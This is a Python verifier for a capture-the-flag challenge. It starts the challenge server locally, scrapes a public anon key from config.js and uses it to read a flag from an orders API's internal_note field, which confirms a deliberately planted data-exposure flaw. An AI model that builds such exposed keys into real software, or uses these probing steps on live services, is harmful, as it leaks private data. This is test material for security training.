"""Standalone verifier for oneshot-padaria-qr."""

from __future__ import annotations

import json
import os
import re
import subprocess
import sys
import tempfile
import time
import urllib.request
from pathlib import Path


def main() -> int:
    expected = "POLYCTF{verify_padaria_qr_ok}"
    with tempfile.TemporaryDirectory() as tmp:
        flag_dir = Path(tmp)
        (flag_dir / "flag1.txt").write_text(expected + "\n", encoding="utf-8")
        port = 18100
        env = os.environ.copy()
        env["POLYCTF_FLAG_DIR"] = str(flag_dir)
        env["PORT"] = str(port)
        srv = Path(__file__).resolve().parent / "app" / "server.py"
        proc = subprocess.Popen([sys.executable, str(srv)], env=env)
        try:
            for _ in range(30):
                try:
                    cfg = urllib.request.urlopen(f"http://127.0.0.1:{port}/config.js", timeout=1).read().decode("utf-8")
                    m = re.search(r'PUBLIC_ANON_KEY:\s*"([^"]+)"', cfg)
                    if not m:
                        continue
                    req = urllib.request.Request(
                        f"http://127.0.0.1:{port}/rest/v1/orders",
                        headers={"X-Api-Key": m.group(1)},
                    )
                    data = json.loads(urllib.request.urlopen(req, timeout=1).read().decode("utf-8"))
                    if any(row.get("internal_note") == expected for row in data):
                        print("OK oneshot-padaria-qr")
                        return 0
                except Exception:
                    time.sleep(0.1)
            print("FAIL oneshot-padaria-qr: flag not leaked via orders API", file=sys.stderr)
            return 1
        finally:
            proc.terminate()
            proc.wait(timeout=5)


if __name__ == "__main__":
    raise SystemExit(main())
